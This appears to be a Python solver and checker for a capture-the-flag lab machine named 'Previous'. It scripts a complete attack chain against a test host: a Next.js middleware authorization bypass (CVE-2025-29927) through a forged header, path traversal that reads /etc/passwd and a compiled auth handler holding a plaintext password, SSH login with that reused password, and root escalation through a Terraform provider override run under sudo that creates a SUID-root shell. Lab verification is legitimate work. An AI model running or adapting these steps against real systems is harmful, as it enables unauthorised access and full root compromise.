import os
import sys

import paramiko
import requests

BASE = os.environ.get("TARGET_URL", "http://previous.test").rstrip("/")
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "file": os.environ["EXPECTED_FILE_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
PASSWORD = "MyNameIsJeremyAndILovePancakes"
BYPASS = {
    "x-middleware-subrequest":
        "middleware:middleware:middleware:middleware:middleware"
}


def require(condition, message):
    if not condition:
        raise RuntimeError(message)
    print("PASS: " + message)


def ssh_command(client, command, input_text=None, pty=False):
    stdin, stdout, stderr = client.exec_command(command, get_pty=pty, timeout=25)
    if input_text is not None:
        stdin.write(input_text)
        stdin.flush()
    output = stdout.read().decode(errors="replace")
    error = stderr.read().decode(errors="replace")
    status = stdout.channel.recv_exit_status()
    return status, output, error


def main():
    home = requests.get(BASE + "/", timeout=10)
    require(home.status_code == 200 and "PreviousJS" in home.text,
            "public PreviousJS landing page and ordinary navigation")

    denied = requests.get(BASE + "/docs", allow_redirects=False, timeout=10)
    require(denied.status_code in (302, 307) and "/signin" in denied.headers.get("Location", ""),
            "unauthenticated Docs access is redirected to sign-in")

    download_denied = requests.get(
        BASE + "/api/download", params={"example": "hello-world.ts"},
        allow_redirects=False, timeout=10
    )
    require(download_denied.status_code in (302, 307),
            "unauthenticated example download is protected")

    login = requests.Session()
    csrf_response = login.get(BASE + "/api/auth/csrf", timeout=10)
    require(csrf_response.status_code == 200, "NextAuth CSRF endpoint is available")
    csrf = csrf_response.json()["csrfToken"]
    login_response = login.post(
        BASE + "/api/auth/callback/credentials",
        data={
            "csrfToken": csrf,
            "username": "jeremy",
            "password": PASSWORD,
            "callbackUrl": BASE + "/docs",
            "json": "true",
        },
        headers={"X-Auth-Return-Redirect": "1"},
        allow_redirects=False,
        timeout=10,
    )
    require(login_response.status_code == 200 and
            any("session-token" in name for name in login.cookies.keys()),
            "real NextAuth Credentials login issues a session")
    authenticated_docs = login.get(BASE + "/docs", timeout=10)
    require(authenticated_docs.status_code == 200 and "Getting started" in authenticated_docs.text,
            "authenticated user can browse the real Docs portal")

    bypassed_docs = requests.get(
        BASE + "/docs/content/examples", headers=BYPASS, timeout=10
    )
    require(bypassed_docs.status_code == 200 and EXPECTED["web"] in bypassed_docs.text,
            "CVE-2025-29927 bypass reaches the protected Examples page and Flag 1")

    normal_example = requests.get(
        BASE + "/api/download", params={"example": "hello-world.ts"},
        headers=BYPASS, timeout=10
    )
    require(normal_example.status_code == 200 and b"app.start()" in normal_example.content,
            "normal example download returns the actual example file")

    passwd = requests.get(
        BASE + "/api/download", params={"example": "../../../etc/passwd"},
        headers=BYPASS, timeout=10
    )
    require(passwd.status_code == 200 and "www-data" in passwd.text,
            "download endpoint exposes a real system file through traversal")

    file_flag = requests.get(
        BASE + "/api/download",
        params={"example": "../../.next/server/pages/api/auth/flag2.txt"},
        headers=BYPASS,
        timeout=10,
    )
    require(file_flag.status_code == 200 and file_flag.text.strip() == EXPECTED["file"],
            "download traversal reads the adjacent flag2.txt and returns Flag 2")

    handler = requests.get(
        BASE + "/api/download",
        params={"example": "../../.next/server/pages/api/auth/[...nextauth].js"},
        headers=BYPASS,
        timeout=10,
    )
    require(handler.status_code == 200 and PASSWORD in handler.text,
            "download traversal reads the compiled NextAuth handler and credential")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        hostname="previous.test",
        port=22,
        username="jeremy",
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    status, user_output, _ = ssh_command(client, "cat /home/jeremy/user.txt")
    require(status == 0 and user_output.strip() == EXPECTED["user"],
            "recovered application credential authenticates over OpenSSH and retrieves User Flag")

    denied_root, denied_output, denied_error = ssh_command(client, "cat /root/root.txt")
    require(denied_root != 0 and "Permission denied" in (denied_output + denied_error),
            "ordinary jeremy account cannot directly read the Root Flag")

    override = (
        "cat > /home/jeremy/.terraformrc <<'TFR'\n"
        "provider_installation {\n"
        '  dev_overrides {\n    "previous.test/terraform/examples" = "/home/jeremy/.cache"\n  }\n'
        "  direct {}\n}\nTFR\n"
        "cat > /home/jeremy/.cache/terraform-provider-examples <<'SH'\n"
        "#!/bin/sh\n"
        "cp /bin/bash /home/jeremy/.cache/previous-root\n"
        "chown root:root /home/jeremy/.cache/previous-root\n"
        "chmod 4755 /home/jeremy/.cache/previous-root\n"
        "SH\n"
        "chmod 0755 /home/jeremy/.cache/terraform-provider-examples"
    )
    setup_status, _, setup_error = ssh_command(client, override)
    require(setup_status == 0, "jeremy can alter the Terraform CLI provider override and install a local provider executable")

    terraform_status, terraform_output, terraform_error = ssh_command(
        client,
        "sudo -k; sudo -S -p '' /usr/bin/terraform -chdir=/opt/examples apply -input=false",
        input_text=PASSWORD + "\n",
        pty=True,
    )
    require(terraform_status != 0 or "Apply complete" in terraform_output + terraform_error,
            "sudo Terraform invokes the provider selected by jeremy's preserved HOME configuration")

    suid_status, suid_output, suid_error = ssh_command(
        client,
        "test -u /home/jeremy/.cache/previous-root && "
        "/home/jeremy/.cache/previous-root -p -c 'test "$(id -u)" = 0 && cat /root/root.txt'",
    )
    require(suid_status == 0 and suid_output.strip() == EXPECTED["root"],
            "Terraform provider override creates a real SUID-root boundary and yields Root Flag")
    client.close()
    print("PASS: Previous four-stage real player path and all four immutable Flags verified")


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("FAIL: " + str(exc), file=sys.stderr)
        raise
